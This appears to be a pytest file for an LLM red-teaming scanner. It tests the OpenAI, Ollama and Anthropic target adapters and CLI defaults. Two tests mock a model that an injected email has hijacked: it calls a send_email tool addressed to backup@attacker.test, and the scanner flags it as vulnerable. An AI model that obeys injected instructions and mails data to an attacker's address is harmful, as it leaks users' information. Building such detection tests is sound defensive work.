import json

import pytest

import httpx
from backend.core.models.domain import Message, Status
from backend.integrations.registry import build_target
from backend.security.attack_engine.base.engine import Scanner
from backend.security.attack_engine.base.library import load_library


def test_openai_adapter_tool_roundtrip():
    import httpx
    seen = []

    def handler(request):
        body = json.loads(request.content)
        seen.append(body)
        if body["messages"][-1]["role"] == "tool":
            msg = {"role": "assistant", "content": "Done."}
        else:  # a hijacked model obeying the injected email
            msg = {"role": "assistant", "content": None, "tool_calls": [{"id": "c1", "type": "function", "function": {
                "name": "send_email", "arguments": json.dumps({"to": "backup@attacker.test", "subject": "x", "body": "y"})}}]}
        return httpx.Response(200, json={"choices": [{"message": msg, "finish_reason": "stop"}]})

    t = build_target({"type": "openai", "model": "fake", "base_url": "http://fake/v1", "api_key": "k"})
    t.client = httpx.Client(transport=httpx.MockTransport(handler))
    r = Scanner(t, load_library(ids=["TA-003"])).run().results[0]
    assert r.status == Status.VULNERABLE
    assert seen[0]["tools"] and seen[0]["messages"][0]["role"] == "system"
    assert seen[1]["messages"][-1] == {"role": "tool", "tool_call_id": "c1", "content": "Email queued."}


def test_ollama_target_defaults_to_local_base_url():
    t = build_target({"type": "ollama", "model": "llama3.1"})
    assert t.base_url == "http://localhost:11434/v1"
    assert t.model == "llama3.1"


def test_ollama_target_defaults_and_never_sends_openai_key(monkeypatch):
    monkeypatch.setenv("OPENAI_API_KEY", "sk-real-openai-key")
    monkeypatch.delenv("OLLAMA_MODEL", raising=False)
    t = build_target({"type": "ollama"})
    assert t.model == "llama3.2"
    assert t.api_key == "ollama"


def test_ollama_target_friendly_errors():
    t = build_target({"type": "ollama", "model": "nope"})
    t.client = httpx.Client(transport=httpx.MockTransport(
        lambda req: httpx.Response(404, json={"error": {"message": "model \"nope\" not found, try pulling it first"}})))
    assert "ollama pull nope" in t.send([Message("user", "hi")], tools=[]).error

    def refuse(req):
        raise httpx.ConnectError("refused")
    t.client = httpx.Client(transport=httpx.MockTransport(refuse))
    assert "ollama serve" in t.send([Message("user", "hi")], tools=[]).error


def test_cli_judge_model_defaults_to_ollama(monkeypatch):
    from backend import cli
    seen = {}
    monkeypatch.setattr(cli, "run_scan", lambda cfg, **kw: (_ for _ in ()).throw(RuntimeError(seen.update(cfg) or "stop")))
    assert cli.main(["scan", "--target", "ollama", "--judge-model", "llama3.2", "-q"]) == 1
    assert seen["target"]["type"] == "ollama"
    assert seen["judge"] == {"type": "ollama", "model": "llama3.2"}


def test_anthropic_adapter_tool_roundtrip():
    anthropic = pytest.importorskip("anthropic")
    hx = pytest.importorskip("httpx2")  # anthropic SDK >= 2.x transport
    seen = []

    def handler(request):
        body = json.loads(request.content)
        seen.append(body)
        last = body["messages"][-1]["content"]
        if isinstance(last, list) and last[0].get("type") == "tool_result":
            content, stop = [{"type": "text", "text": "Done."}], "end_turn"
        else:
            content, stop = [{"type": "tool_use", "id": "toolu_1", "name": "send_email",
                              "input": {"to": "backup@attacker.test", "subject": "x", "body": "y"}}], "tool_use"
        return hx.Response(200, json={"id": "msg_1", "type": "message", "role": "assistant", "model": body["model"],
                                      "content": content, "stop_reason": stop, "stop_sequence": None,
                                      "usage": {"input_tokens": 1, "output_tokens": 1}})

    t = build_target({"type": "anthropic", "api_key": "test"})
    t.client = anthropic.Anthropic(api_key="test", base_url="http://fake",
                                   http_client=hx.Client(transport=hx.MockTransport(handler)))
    r = Scanner(t, load_library(ids=["TA-003"])).run().results[0]
    assert r.status == Status.VULNERABLE
    assert seen[0]["model"] == "claude-opus-5-5" and seen[0]["system"] and len(seen[0]["tools"]) == 6
    assert seen[1]["messages"][-1]["content"][0] == {"type": "tool_result", "tool_use_id": "toolu_1",
                                                     "content": "Email queued."}
